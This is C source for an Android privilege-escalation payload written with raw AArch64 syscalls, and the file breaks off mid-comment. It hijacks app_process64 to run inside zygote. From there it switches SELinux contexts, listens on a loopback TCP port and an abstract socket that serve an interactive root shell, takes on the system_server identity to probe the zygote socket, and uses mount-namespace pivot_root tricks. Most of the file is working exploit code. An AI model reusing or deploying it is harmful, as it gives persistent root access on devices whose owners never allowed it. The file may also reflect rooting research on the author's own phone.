/*
 * u466 payload v12 — hybrid flow + v2 probes (PuraRoot app + one adb).
 *
 * uid != 0 (shell execs of the patched app_process64: am/pm wrappers)
 *     -> passthrough to the real binary (linker64 /data/local/tmp/.a64,
 *        or .origsh/.orig fallbacks).
 * uid == 0 && zygote domain (zygote restart after the crasher fires)
 *     -> 1. fork the root server child: setsid() + setcon(untrusted_app)
 *           + serve abstract \0u466 + tcp39546 forever. Independent of
 *           the parent => persistent root on a working phone.
 *     -> 2. fork the v2 HELPER: setresuid(1000) -> setcon
 *           system_server_startup -> setcon system_server -> listen
 *           tcp39547 -> guarded connect /dev/socket/zygote (only when
 *           getuid()==1000: a wrong-uid connect throws
 *           ZygoteSecurityException which zygote does NOT catch) ->
 *           serve the step log on tcp39547 + file .v2helper.
 *     -> 3. fork the v2 CONTAINER: unshare(NEWNS) + rprivate, then
 *           tmpfs on /data/system, bind /system/bin + /proc,
 *           pivot_root — every step errno-logged and handed to a
 *           serve-child (setcon'd untrusted, tcp39548). Mounts run
 *           ONLY if unshare+rprivate succeeded => never touch the
 *           host namespace. Private ns lives on with the child.
 *     -> 4. parent polls for the shell's restore of app_process64 and
 *           execs the REAL zygote => homescreen.
 *
 * No libc: raw AArch64 syscalls only.
 */
typedef unsigned long ul;



static long sc(ul n, ul a, ul b, ul c, ul d, ul e, ul f)
{
	register ul x0 __asm__("x0") = a;
	register ul x1 __asm__("x1") = b;
	register ul x2 __asm__("x2") = c;
	register ul x3 __asm__("x3") = d;
	register ul x4 __asm__("x4") = e;
	register ul x5 __asm__("x5") = f;
	register ul x8 __asm__("x8") = n;

	__asm__ volatile("svc 0"
			 : "+r"(x0)
			 : "r"(x8), "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5)
			 : "memory");
	return (long)x0;
}

static long slen(const char *s)
{
	long n = 0;

	while (s[n])
		n++;
	return n;
}

static void wstr(int fd, const char *s)
{
	if (fd >= 0)
		(void)sc(64, (ul)fd, (ul)s, (ul)slen(s), 0, 0, 0);
}

#define AT_FDCWD ((ul)-100)
#define O_WRCREATE2 (1 | 64 | 1024)	/* O_WRONLY|O_CREAT|O_APPEND */
#define O_WRT (1 | 64 | 512)		/* O_WRONLY|O_CREAT|O_TRUNC */

static char **g_envp;


/* switch this process to an app domain that CAN exec /system/bin/sh.
 * zygote has `allow zygote appdomain:process dyntransition`. */
static void setcon_untrusted(void)
{
	int fd = (int)sc(56, AT_FDCWD, (ul)"/proc/self/attr/current", 1, 0,
			  0, 0);	/* O_WRONLY */

	if (fd >= 0) {
		(void)sc(64, (ul)fd, (ul)"u:r:untrusted_app:s0", 20, 0, 0,
			 0);
		(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
	}
}

/*
 * uid2000 handoff (am/pm/uiautomator execs of the patched
 * app_process64 while the window is open): the real binary lives at
 * /data/local/tmp/.a64 (shell_data_file, shell CAN exec it) and runs
 * through linker64 ([unrestricted] namespace, NO LD_LIBRARY_PATH).
 */
static void handoff(char **argv, char **envp)
{
	char *na[20];
	int i, j = 0;

	na[j++] = (char *)"linker64";
	na[j++] = (char *)"/data/local/tmp/.a64";
	for (i = 1; argv[i] && j < 18; i++)
		na[j++] = argv[i];
	na[j] = 0;
	sc(221, (ul)"/system/bin/linker64", (ul)na, (ul)envp, 0, 0, 0);

	/* fallbacks */
	{
		const char *ot = "/data/local/tmp/.orig";
		char *a0 = argv[0] ? argv[0] : (char *)"";
		long l = 0;

		while (a0[l])
			l++;
		if (l >= 2 && a0[l - 1] == 'h' && a0[l - 2] == 's' &&
		    (l == 2 || a0[l - 3] == '/'))
			ot = "/data/local/tmp/.origsh";
		sc(221, (ul)ot, (ul)argv, (ul)envp, 0, 0, 0);
	}
	sc(93, 127, 0, 0, 0, 0, 0);
}

static int in_zygote(void)
{
	char b[64];
	int fd = (int)sc(56, AT_FDCWD, (ul)"/proc/self/attr/current", 0, 0,
			 0, 0);
	long n, i;

	if (fd < 0)
		return 0;
	n = sc(63, (ul)fd, (ul)b, 63, 0, 0, 0);
	(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
	if (n <= 0)
		return 0;
	for (i = 0; i + 6 <= n; i++)
		if (b[i] == 'z' && b[i + 1] == 'y' && b[i + 2] == 'g' &&
		    b[i + 3] == 'o' && b[i + 4] == 't' && b[i + 5] == 'e')
			return 1;
	return 0;
}

static void hang(void)
{
	for (;;) {
		long ts[2];

		ts[0] = 0x7fffffff;
		ts[1] = 0;
		(void)sc(101, (ul)ts, 0, 0, 0, 0, 0);	/* nanosleep */
	}
}

/* ===================== v2 probe infrastructure ===================== */

static char vlog[4096];
static int vln;
static const char *vpath;	/* per-role breadcrumb file (set at entry) */
static int vpipe = -1;		/* container parent: pipe to serve-child */

static void vapp(const char *s)
{
	long n = slen(s), i;

	if (vln + n >= (long)sizeof(vlog))
		return;			/* full: drop, never overflow */
	for (i = 0; i < n; i++)
		vlog[vln + i] = s[i];
	vln += (int)n;
}

static void vnum(long v)
{
	char t[24];
	int i = 23;
	unsigned long u;

	t[23] = 0;
	if (v < 0) {
		vapp("-");
		u = (unsigned long)(-v);
	} else {
		u = (unsigned long)v;
	}
	if (u == 0) {
		vapp("0");
		return;
	}
	while (u && i > 0) {
		t[--i] = (char)('0' + (u % 10));
		u /= 10;
	}
	vapp(t + i);
}

static void vfile(const char *path);

/* r<0 from sc() is -errno: log it verbatim (P40pro lesson: every step).
 * Also persists the full log after EVERY step so a dying process leaves
 * its last completed step on disk (read back via the terminal: appdomain
 * holds system_data_file read). */
static void vstep(const char *name, long r)
{
	vapp(name);
	if (r < 0) {
		vapp("=ERR-");
		vnum(-r);
	} else {
		vapp("=OK");
	}
	vapp("\n");
	if (vpath)
		vfile(vpath);
	if (vpipe >= 0)
		(void)sc(64, (ul)vpipe, (ul)vlog, (ul)vln, 0, 0, 0);
}

static long setcon_ctx(const char *ctx)
{
	int fd = (int)sc(56, AT_FDCWD, (ul)"/proc/self/attr/current", 1, 0,
			  0, 0);	/* O_WRONLY */
	long r;

	if (fd < 0)
		return fd;
	r = sc(64, (ul)fd, (ul)ctx, (ul)slen(ctx), 0, 0, 0);
	(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
	return r;
}

static void vctx(const char *tag)
{
	char b[72];
	long n, i;
	int fd = (int)sc(56, AT_FDCWD, (ul)"/proc/self/attr/current", 0, 0,
			  0, 0);

	vapp(tag);
	vapp(" ctx=");
	if (fd < 0) {
		vapp("openERR-");
		vnum(-fd);
		vapp("\n");
		return;
	}
	n = sc(63, (ul)fd, (ul)b, 71, 0, 0, 0);
	(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
	if (n <= 0) {
		vapp("readERR\n");
		return;
	}
	for (i = 0; i < n && b[i] && b[i] != '\n'; i++) {
		char c[2];

		c[0] = b[i];
		c[1] = 0;
		vapp(c);
	}
	vapp("\n");
}

static long mkd(const char *p)
{
	return sc(34, AT_FDCWD, (ul)p, 0755, 0, 0, 0);	/* mkdirat */
}

/* bind 127.0.0.1:port + listen; returns fd or -errno (caller logs). */
static long tcp_listen(int port)
{
	long s, r;
	char b[16];
	int i;

	s = sc(198, 2, 1, 0, 0, 0, 0);	/* AF_INET, SOCK_STREAM */
	if (s < 0)
		return s;
	for (i = 0; i < 16; i++)
		b[i] = 0;
	b[0] = 2;			/* AF_INET */
	b[2] = (char)((port >> 8) & 0xff);
	b[3] = (char)(port & 0xff);
	b[4] = 127;
	b[7] = 1;
	r = sc(200, (ul)s, (ul)b, 16, 0, 0, 0);
	if (r < 0) {
		(void)sc(57, (ul)s, 0, 0, 0, 0, 0);
		return r;
	}
	r = sc(201, (ul)s, 8, 0, 0, 0, 0);
	if (r < 0) {
		(void)sc(57, (ul)s, 0, 0, 0, 0, 0);
		return r;
	}
	return s;
}

static void serve_log(long lfd)
{
	/* ignore SIGPIPE: a client that disconnects mid-write must not
	 * kill the log server (rt_sigaction, sa_handler=SIG_IGN). */
	{
		long sa[4];

		sa[0] = 1;
		sa[1] = 0;
		sa[2] = 0;
		sa[3] = 0;
		(void)sc(134, 13, (ul)sa, 0, 8, 0, 0);
	}
	for (;;) {
		long c = sc(202, (ul)lfd, 0, 0, 0, 0, 0);

		if (c >= 0) {
			(void)sc(64, (ul)c, (ul)vlog, (ul)vln, 0, 0, 0);
			(void)sc(57, (ul)c, 0, 0, 0, 0, 0);
		} else {
			long ts[2];

			ts[0] = 1;
			ts[1] = 0;
			(void)sc(101, (ul)ts, 0, 0, 0, 0, 0);
		}
	}
}

static void vfile(const char *path)
{
	int fd = (int)sc(56, AT_FDCWD, (ul)path, O_WRT, 0644, 0, 0);

	if (fd >= 0) {
		(void)sc(52, (ul)fd, 0644, 0, 0, 0, 0);	/* fchmod: umask
							 * is 0077 here */
		(void)sc(64, (ul)fd, (ul)vlog, (ul)vln, 0, 0, 0);
		(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
	}
}

/* breadcrumb channel: /dev/kmsg, readable via dmesg (v4-proven). Write
 * the whole vlog line-by-line so the LAST entry before a death shows
 * exactly which step completed. */
static void ksync(void)
{
	int fd = (int)sc(56, AT_FDCWD, (ul)"/dev/kmsg", 1, 0, 0, 0);
	int i, ls = 0;

	if (fd < 0)
		return;
	for (i = 0; i <= vln; i++) {
		if (i == vln || vlog[i] == '\n') {
			if (i > ls)
				(void)sc(64, (ul)fd, (ul)(vlog + ls),
					 (ul)(i - ls + 1), 0, 0, 0);
			ls = i + 1;
		}
	}
	(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
}

static void kline(const char *s)
{
	int fd = (int)sc(56, AT_FDCWD, (ul)"/dev/kmsg", 1, 0, 0, 0);

	if (fd >= 0) {
		(void)sc(64, (ul)fd, (ul)s, (ul)slen(s), 0, 0, 0);
		(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
	}
}

/* v2.8: privatize our own file-backed pages BEFORE go.sh restores.
 * The restore's kTLS write rewrites app_process64's page cache in
 * place; a process whose text lives in those pages dies with it
 * (observed: payload A dies at every restore; v11 survived only
 * because its whole image sat in one page that the restore's
 * first-diff happened not to disturb). mprotect(RW) + write-back
 * same byte = COW -> private copies the restore can never touch.
 * zygote holds process { execmem } so mprotect back to RX is avc-clean. */
static long cow_rx_result = 0;

static void cow_own_pages(void)
{
	long r;

	/* v3.11: this run's result must not be confused with an old
	 * one — O_WRCREATE2 appends, so unlink first (unlinkat=35). */
	(void)sc(35, AT_FDCWD, (ul)"/data/dalvik-cache/.cow", 0, 0, 0, 0);

	/* v3.9 FIXED: mprotect must keep PROT_EXEC during the window —
	 * v2.12 used RW (prot=3), which strips X from the very page we
	 * are executing from => next instruction fetch = NX fault =>
	 * instant silent SIGSEGV (that's why v2.12 never appeared!).
	 * RWX (prot=7) keeps X: no fault, write still COWs. zygote holds
	 * process { execmem } so RWX is avc-clean. Layout (v3.8 build):
	 * LOAD1 = 0x400000..0x402138 (3 pages), LOAD2 .data = 0x412138. */
	r = sc(226, 0x400000, 0x3000, 7, 0, 0, 0);	/* mprotect RWX */
	vstep("cow_rwx_code", r);
	if (r == 0) {
		unsigned long a;

		for (a = 0x400000; a < 0x403000; a += 0x1000) {
			unsigned char *p = (unsigned char *)a;
			unsigned char b = p[0];

			p[0] = b;			/* write -> private COW copy */
		}
		r = sc(226, 0x400000, 0x3000, 5, 0, 0, 0);	/* back to R|X */
		vstep("cow_rx_code", r);
		cow_rx_result = r;
	}
	/* LOAD2 .data at 0x412138: already RW -> plain write COWs it. */
	{
		unsigned char *p = (unsigned char *)0x412138;
		unsigned char b = *p;

		*p = b;
	}
	vapp("cow done\n");
	/* v3.10: persist the mprotect results to a shell-readable marker
	 * (sdcard is dead during the stall, kmsg unreadable by zygote) —
	 * distinguishes "mprotect failed -> text unprotected" from
	 * "text private -> restore's collateral hit anon pages". */
	{
		int cf = (int)sc(56, AT_FDCWD, (ul)"/data/dalvik-cache/.cow",
				  O_WRCREATE2, 0644, 0, 0);

		if (cf >= 0) {
			char cb2[48];
			int ci = 47;
			unsigned long u;

			cb2[47] = 0;
			cb2[--ci] = '|';
			u = (unsigned long)(cow_rx_result < 0 ? -cow_rx_result : 0);
			do { cb2[--ci] = (char)('0' + (u % 10)); u /= 10; } while (u && ci > 0);
			cb2[--ci] = 'x';
			u = (unsigned long)(r < 0 ? 0 : 1);
			cb2[--ci] = (char)('0' + u);
			cb2[--ci] = '|';
			(void)sc(64, (ul)cf, (ul)(cb2 + ci), (ul)(47 - ci), 0, 0, 0);
			(void)sc(52, (ul)cf, 0644, 0, 0, 0, 0);
			(void)sc(57, (ul)cf, 0, 0, 0, 0, 0);
		}
	}
}

/*
 * v3.11 DIAGNOSTICS: pinpoint where the parent dies at restore.
 *   .d1 = poll saw the restore (e_type 03)
 *   .d2/.d3/.d4 = parent forked server/helper/container
 *   .d5 = parent about to exec real zygote
 *   .hb = guard heartbeat: "<parentstate><e_type>\n" every 500ms
 *         (guard = child forked AFTER cow -> private text -> it rides
 *          out the restore and reports the parent's fate)
 *   .glast = why the guard stopped watching ("gone"/"zombie"/"cap")
 */
/* v3.12: signal-recording infrastructure. aarch64 rt_sigaction=134,
 * rt_sigreturn=139. The restorer MUST be pure asm: rt_sigreturn needs
 * sp pointing at the kernel-built sigframe (any prologue breaks it). */
/* inline restorer: verified NO prologue -> first insn is mov x8,#139,
 * so sp still points at the kernel sigframe when rt_sigreturn runs.
 * (a top-level __asm__ block made ld pad 53KB of file gap — avoid.) */
static void sig_restorer(void)
{
	__asm__ volatile("mov x8, #139\n\tsvc #0");
}

static void sigh(int s)
{
	char b[8];
	int i = 0, fd;
	long v = s;

	if (v == 0)
		b[i++] = '0';
	else {
		char t[8];
		int k = 0;

		while (v) {
			t[k++] = (char)('0' + (v % 10));
			v /= 10;
		}
		while (k)
			b[i++] = t[--k];
	}
	b[i++] = '\n';
	/* append to .sig: mkapp-style (O_WRONLY|O_CREAT|O_APPEND) */
	fd = (int)sc(56, AT_FDCWD, (ul)"/data/dalvik-cache/.sig",
		     0x441, 0644, 0, 0);
	if (fd >= 0) {
		(void)sc(64, (ul)fd, (ul)b, (ul)i, 0, 0, 0);
		(void)sc(52, (ul)fd, 0644, 0, 0, 0, 0);
		(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
	}
}

static void install_handlers(void)
{
	struct {
		ul h, f, r, m;
	} act;
	int i;

	act.h = (ul)sigh;
	act.f = 0x04000000L;	/* SA_RESTORER */
	act.r = (ul)sig_restorer;
	act.m = 0;
	/* catch everything except KILL(9)/CHLD(17)/STOP(19) */
	for (i = 1; i < 32; i++) {
		if (i == 9 || i == 17 || i == 19)
			continue;
		(void)sc(134, (ul)i, (ul)&act, 0, 8, 0, 0);
	}
}

static int ptoa(char *b, long v)
{
	char t[24];
	int i = 24, j = 0;

	if (v == 0)
		t[--i] = '0';
	while (v > 0) {
		t[--i] = (char)('0' + (v % 10));
		v /= 10;
	}
	while (i < 24)
		b[j++] = t[i++];
	return j;
}

static void mk(const char *path, const char *s)
{
	int fd = (int)sc(56, AT_FDCWD, (ul)path, 0x241, 0644, 0, 0);
	long n = 0;

	if (fd < 0)
		return;
	while (s[n])
		n++;
	(void)sc(64, (ul)fd, (ul)s, (ul)n, 0, 0, 0);
	(void)sc(52, (ul)fd, 0644, 0, 0, 0, 0);
	(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
}

static void mkapp(const char *path, const char *s)
{
	int fd = (int)sc(56, AT_FDCWD, (ul)path, 0x441, 0644, 0, 0);
	long n = 0;

	if (fd < 0)
		return;
	while (s[n])
		n++;
	(void)sc(64, (ul)fd, (ul)s, (ul)n, 0, 0, 0);
	(void)sc(52, (ul)fd, 0644, 0, 0, 0, 0);
	(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
}

static void guard_loop(void)
{
	long ppid = sc(173, 0, 0, 0, 0, 0, 0);	/* getppid = payload A */
	long ticks = 0;
	char hdr[48];
	int hi = 0;

	hdr[hi++] = 'g';
	hi += ptoa(hdr + hi, sc(172, 0, 0, 0, 0, 0, 0));	/* getpid */
	hdr[hi++] = ' ';
	hdr[hi++] = 'p';
	hi += ptoa(hdr + hi, ppid);
	hdr[hi++] = '\n';
	hdr[hi] = 0;
	mk("/data/dalvik-cache/.hb", hdr);	/* truncate: fresh run */
	/* stale markers from an earlier run would mislead the reading */
	(void)sc(35, AT_FDCWD, (ul)"/data/dalvik-cache/.d1", 0, 0, 0, 0);
	(void)sc(35, AT_FDCWD, (ul)"/data/dalvik-cache/.d2", 0, 0, 0, 0);
	(void)sc(35, AT_FDCWD, (ul)"/data/dalvik-cache/.d3", 0, 0, 0, 0);
	(void)sc(35, AT_FDCWD, (ul)"/data/dalvik-cache/.d4", 0, 0, 0, 0);
	(void)sc(35, AT_FDCWD, (ul)"/data/dalvik-cache/.d5", 0, 0, 0, 0);
	(void)sc(35, AT_FDCWD, (ul)"/data/dalvik-cache/.glast", 0, 0, 0, 0);
	(void)sc(35, AT_FDCWD, (ul)"/data/dalvik-cache/.sig", 0, 0, 0, 0);
	(void)sc(35, AT_FDCWD, (ul)"/data/dalvik-cache/.poll", 0, 0, 0, 0);

	for (;;) {
		char pth[64], buf[320], line[8];
		int fd, i, plen = 0;
		long n;
		char st = '?', et = '?';

		pth[0] = 0;
		{
			const char *pre = "/proc/";
			int k = 0;

			while (pre[k]) {
				pth[k] = pre[k];
				k++;
			}
			plen = k;
		}
		plen += ptoa(pth + plen, ppid);
		pth[plen++] = '/';
		pth[plen++] = 's';
		pth[plen++] = 't';
		pth[plen++] = 'a';
		pth[plen++] = 't';
		pth[plen] = 0;

		fd = (int)sc(56, AT_FDCWD, (ul)pth, 0, 0, 0, 0);
		if (fd < 0) {
			mkapp("/data/dalvik-cache/.hb", "GONE\n");
			mk("/data/dalvik-cache/.glast", "gone");
			break;
		}
		n = sc(67, (ul)fd, (ul)buf, 319, 0, 0, 0);
		(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
		if (n > 0) {
			int last = -1;

			buf[n] = 0;
			for (i = 0; i < (int)n - 1; i++) {
				if (buf[i] == ')' && buf[i + 1] == ' ')
					last = i;
			}
			if (last >= 0 && last + 2 < (int)n)
				st = buf[last + 2];
		}

		/* v3.15: never open the watched file (post-write openers
		 * get killed) — report '-' instead of e_type. */
		et = '-';

		line[0] = st;
		line[1] = et;
		line[2] = '\n';
		line[3] = 0;
		mkapp("/data/dalvik-cache/.hb", line);

		if (st == 'Z') {
			mk("/data/dalvik-cache/.glast", "zombie");
			break;
		}
		{
			long ts[2];

			ts[0] = 4;
			ts[1] = 0;
			(void)sc(101, (ul)ts, 0, 0, 0, 0, 0);
		}
		ticks++;
		if (ticks >= 1200) {	/* 10 min cap */
			mk("/data/dalvik-cache/.glast", "cap");
			break;
		}
	}
	sc(93, 0, 0, 0, 0, 0, 0);
}

/*
 * HELPER: lands uid1000 + system_server domain (all three transitions
 * policy-verified), then opens two channels:
 *  - tcp39547 log server (system_server self-tcp + name_bind verified)
 *  - /data/local/tmp/.v2helper file (binderservicedomain attr -> write)
 * and probes the real zygote socket with the uid==1000 hard guard.
 */
static void v2_helper(void)
{
	long r, uid, s;

	(void)sc(157, 0, 0, 0, 0, 0, 0);	/* setsid */
	vpath = "/data/system/.v2helper";
	vapp("v2 helper start\n");
	kline("v2h: start\n");
	vfile(vpath);
	uid = sc(174, 0, 0, 0, 0, 0, 0);	/* getuid */
	vapp("uid0=");
	vnum(uid);
	vapp("\n");

	/* gid first (caps still full), then uid (drops caps: not needed
	 * after — bind is >1024, setcon/connect need no capability). */
	r = sc(149, 1000, 1000, 1000, 0, 0, 0);	/* setresgid */
	vstep("setresgid1000", r);
	r = sc(147, 1000, 1000, 1000, 0, 0, 0);	/* setresuid */
	vstep("setresuid1000", r);
	uid = sc(174, 0, 0, 0, 0, 0, 0);
	vapp("uid1=");
	vnum(uid);
	vapp("\n");
	ksync();

	r = setcon_ctx("u:r:system_server_startup:s0");
	vstep("setcon_startup", r);
	r = setcon_ctx("u:r:system_server:s0");
	vstep("setcon_system_server", r);
	vctx("helper");
	ksync();

	s = tcp_listen(39547);
	vstep("listen39547", s);
	ksync();
	if (s < 0) {
		vfile(vpath);
		hang();
	}

	/* zygote socket probe — HARD GUARD: only at uid1000. The fd is
	 * held open on success (no close => no EOF => zygote's read loop
	 * never fires on us; failed connects are closed, harmless). */
	if (uid == 1000) {
		char ua[24];
		const char *zp = "/dev/socket/zygote";
		long i, lastr = 0;
		int tries;

		for (i = 0; i < 24; i++)
			ua[i] = 0;
		ua[0] = 1;		/* AF_UNIX */
		for (i = 0; zp[i]; i++)
			ua[2 + i] = zp[i];
		ua[2 + i] = 0;
		for (tries = 1; tries <= 30; tries++) {
			long c = sc(198, 1, 1, 0, 0, 0, 0);

			if (c < 0) {
				lastr = c;
				break;
			}
			r = sc(203, (ul)c, (ul)ua, (ul)(2 + i + 1), 0, 0, 0);
			if (r >= 0) {
				vapp("zygote_connect=OK try=");
				vnum(tries);
				vapp(" (fd held open)\n");
				break;
			}
			lastr = r;
			(void)sc(57, (ul)c, 0, 0, 0, 0, 0);
			{
				long ts[2];

				ts[0] = 1;
				ts[1] = 0;
				(void)sc(101, (ul)ts, 0, 0, 0, 0, 0);
			}
		}
		if (tries > 30) {
			vapp("zygote_connect=ERR-");
			vnum(-lastr);
			vapp(" after 30 tries\n");
		}
	} else {
		vapp("zygote_connect SKIPPED (uid!=1000)\n");
	}

	ksync();
	vfile(vpath);
	kline("v2h: serving\n");
	serve_log(s);
}

/*
 * CONTAINER: private mount-namespace probe. All mounts are gated on
 * unshare+make-rprivate having succeeded, so the host namespace can
 * never be affected. The serve-child is forked BEFORE any mount work:
 * it keeps the host root view (per-process fs_struct), setcons, binds
 * tcp39548 and relays the parent's log over a pipe.
 */
static void v2_container(void)
{
	long r, pid;
	int pr[2];

	(void)sc(157, 0, 0, 0, 0, 0, 0);	/* setsid */
	vpath = "/sdcard/v2p.log";
	vapp("v2 container start\n");
	kline("v2c: start\n");
	vfile(vpath);

	r = sc(59, (ul)pr, 0, 0, 0, 0, 0);	/* pipe2 */
	vstep("pipe2", r);
	vpipe = pr[1];
	ksync();
	if (r < 0) {
		sc(93, 1, 0, 0, 0, 0, 0);
		return;
	}

	r = sc(97, 0x20000, 0, 0, 0, 0, 0);	/* unshare(CLONE_NEWNS) */
	vstep("unshare_NEWNS", r);
	if (r == 0) {
		r = sc(40, 0, (ul)"/", 0, 0x44000, 0, 0);	/* MS_REC|MS_PRIVATE */
		vstep("make_rprivate", r);
	}
	if (r != 0)
		vapp("mounts SKIPPED (unsafe without private ns)\n");
	ksync();

	pid = sc(220, 17, 0, 0, 0, 0, 0);	/* fork serve-child */
	if (pid == 0) {
		long s;

		(void)sc(57, (ul)pr[1], 0, 0, 0, 0, 0);	/* close write */
		vpath = "/sdcard/v2d.log";
		kline("v2c: child branch\n");
		vfile(vpath);
		r = setcon_ctx("u:r:untrusted_app:s0");
		vstep("child_setcon_untrusted", r);
		vctx("child");
		ksync();
		s = tcp_listen(39548);
		vstep("child_listen39548", s);
		ksync();
		/* collect the parent's log (blocks until parent's EOF) */
		for (;;) {
			char tb[1024];
			long n = sc(63, (ul)pr[0], (ul)tb, 1024, 0, 0, 0);
			long i;

			if (n <= 0)
				break;
			for (i = 0; i < n && vln < (long)sizeof(vlog) - 1; i++)
				vlog[vln++] = tb[i];
		}
		if (s < 0) {
			kline("v2c: child listen FAILED\n");
			vfile(vpath);
			hang();
		}
		kline("v2c: child serving\n");
		serve_log(s);
	}
	(void)sc(57, (ul)pr[0], 0, 0, 0, 0, 0);	/* parent: close read */

	if (r == 0) {	/* unshare+rprivate ok (r holds rprivate result) */
		/* context= => fresh inodes get sid tmpfs (add_name +
		 * mounton both held on tmpfs by zygote); else plain. */
		long t = sc(40, (ul)"tmpfs", (ul)"/data/system",
			    (ul)"tmpfs", 0,
			    (ul)"mode=0755,context=u:object_r:tmpfs:s0", 0);

		vstep("tmpfs_context", t);
		if (t < 0) {
			t = sc(40, (ul)"tmpfs", (ul)"/data/system",
			      (ul)"tmpfs", 0, (ul)"mode=0755", 0);
			vstep("tmpfs_plain", t);
		}
		ksync();
		t = mkd("/data/system/.old");
		vstep("mkdir_old", t);
		t = mkd("/data/system/bin");
		vstep("mkdir_bin", t);
		t = mkd("/data/system/proc");
		vstep("mkdir_proc", t);
		t = sc(40, (ul)"/system/bin", (ul)"/data/system/bin", 0,
		       0x1000, 0, 0);	/* MS_BIND */
		vstep("bind_bin", t);
		t = sc(40, (ul)"/proc", (ul)"/data/system/proc", 0, 0x1000, 0, 0);
		vstep("bind_proc", t);
		ksync();
		t = sc(41, (ul)"/data/system", (ul)"/data/system/.old",
		       0, 0, 0, 0);
		vstep("pivot_root", t);
		t = sc(49, (ul)"/", 0, 0, 0, 0, 0);
		vstep("chdir_root", t);
		{
			int fd = (int)sc(56, AT_FDCWD,
					 (ul)"/bin/app_process64", 0, 0, 0, 0);

			vstep("open_bin_app64", (long)fd);
			if (fd >= 0)
				(void)sc(57, (ul)fd, 0, 0, 0, 0, 0);
		}
		vctx("container_pre_setcon");
		ksync();
		t = setcon_ctx("u:r:untrusted_app:s0");
		vstep("container_setcon", t);
		vctx("container_post_setcon");
		ksync();
	}

	/* hand the accumulated log to the serve-child, then leave: the
	 * child (and the private ns it holds) outlive us. */
	if (pid > 0) {
		long off = 0;

		while (off < vln) {
			long n = sc(64, (ul)pr[1], (ul)(vlog + off),
				   (ul)(vln - off), 0, 0, 0);

			if (n <= 0)
				break;
			off += n;
		}
	}
	(void)sc(57, (ul)pr[1], 0, 0, 0, 0, 0);
	sc(93, 0, 0, 0, 0, 0, 0);	/* exit(0) */
}

/*
 * Root shell server on abstract \0u466 (v8-proven body). Runs in the
 * forked child AFTER setsid(): survives the parent's recovery exit.
 * setcon here + retried per-connection (v8 lesson): the one domain
 * that can exec /system/bin/sh.
 */
static void server_loop(void)
{
	long s, t, c, p;
	char sa[7];
	struct {
		int fd;
		short ev;
		short rev;
	} fds[2];

	vpath = "/sdcard/v2s.log";
	vapp("server: start\n");
	vfile(vpath);
	setcon_untrusted();
	vapp("server: setcon done\n");
	vfile(vpath);
	s = sc(198, 1, 1, 0, 0, 0, 0);	/* AF_UNIX, SOCK_STREAM */
	sa[0] = 1;
	sa[1] = 0;
	sa[2] = 0;			/* abstract */
	sa[3] = 'u';
	sa[4] = '4';
	sa[5] = '6';
	sa[6] = '6';
	if (s >= 0 && sc(200, (ul)s, (ul)sa, 7, 0, 0, 0) != 0)
		s = -1;
	if (s >= 0 && sc(201, (ul)s, 1, 0, 0, 0, 0) != 0)
		s = -1;

	/* v13: ALSO listen on TCP 127.0.0.1:39546. The app cannot use
	 * the abstract unix socket (Huawei kernel denies untrusted_app
	 * -> untrusted_app connectto at runtime despite policy), but
	 * TCP loopback is fully allowed (name_bind + self tcp perms). */
	t = sc(198, 2, 1, 0, 0, 0, 0);	/* AF_INET, SOCK_STREAM */
	if (t >= 0) {
		char b[16];
		long i;

		for (i = 0; i < 16; i++)
			b[i] = 0;
		b[0] = 2;		/* AF_INET */
		b[2] = (char)0x9a;	/* port 39546 (network order) */
		b[3] = (char)0x7a;
		b[4] = 127;
		b[7] = 1;		/* 127.0.0.1 */
		if (sc(200, (ul)t, (ul)b, 16, 0, 0, 0) != 0 ||
		    sc(201, (ul)t, 8, 0, 0, 0, 0) != 0) {
			(void)sc(57, (ul)t, 0, 0, 0, 0, 0);
			t = -1;
		}
	}

	if (s < 0 && t < 0)
		sc(93, 1, 0, 0, 0, 0, 0);
	vapp("server: listening (unix=");
	vnum(s);
	vapp(" tcp=");
	vnum(t);
	vapp(")\n");
	vfile(vpath);
	ksync();

	for (;;) {
		fds[0].fd = (int)s;
		fds[0].ev = 1;		/* POLLIN */
		fds[0].rev = 0;
		fds[1].fd = (int)t;
		fds[1].ev = 1;
		fds[1].rev = 0;
		if (sc(73, (ul)fds, (t < 0) ? 1 : 2, 0, 0, 0, 0) < 0)
			continue;
		c = -1;
		if (s >= 0 && fds[0].rev)
			c = sc(202, (ul)s, 0, 0, 0, 0, 0);
		else if (t >= 0 && fds[1].rev)
			c = sc(202, (ul)t, 0, 0, 0, 0, 0);
		if (c >= 0) {
			p = sc(220, 17, 0, 0, 0, 0, 0);
			if (p == 0) {
				char *sh[3];
				char **ev = g_envp;

				setcon_untrusted();	/* retry: may have
							 * failed in parent */
				sh[0] = (char *)"/system/bin/sh";
				sh[1] = (char *)"-i";
				sh[2] = 0;
				/* dup3(c,0/1/2,0) */
				(void)sc(24, (ul)c, 0, 0, 0, 0, 0);
				(void)sc(24, (ul)c, 1, 0, 0, 0, 0);
				(void)sc(24, (ul)c, 2, 0, 0, 0, 0);
				if (c > 2)
					(void)sc(57, (ul)c, 0, 0, 0, 0, 0);
				sc(221, (ul)"/system/bin/sh", (ul)sh, (ul)ev,
				   0, 0, 0);
				(void)sc(64, (ul)c, (ul)"X", 1, 0, 0, 0);
				sc(93, 127, 0, 0, 0, 0, 0);
			}
			(void)sc(57, (ul)c, 0, 0, 0, 0, 0);
		}
	}
}

/*
 * The C prologue would adjust sp BEFORE any inline asm could read the
 * kernel's entry stack (argc/argv live there) — so _start is pure
 * file-scope assembly.
 */
__asm__(
	".global _start\n"
	".type _start, %function\n"
	"_start:\n"
	"	mov x0, sp\n"
	"	b pw_main\n"
);

/* format unsigned long -> decimal at b; returns length */
static int ufmt(char *b, long v)
{
	char t[8];
	int k = 0, n = 0;

	if (v == 0)
		t[k++] = '0';
	while (v) {
		t[k++] = (char)('0' + (v % 10));
		v /= 10;
	}
	while (k)
		b[n++] = t[--k];
	return n;
}

/* PR_SET_NAME (aarch64 prctl = 167 — NOT 156!) — comm is writable and
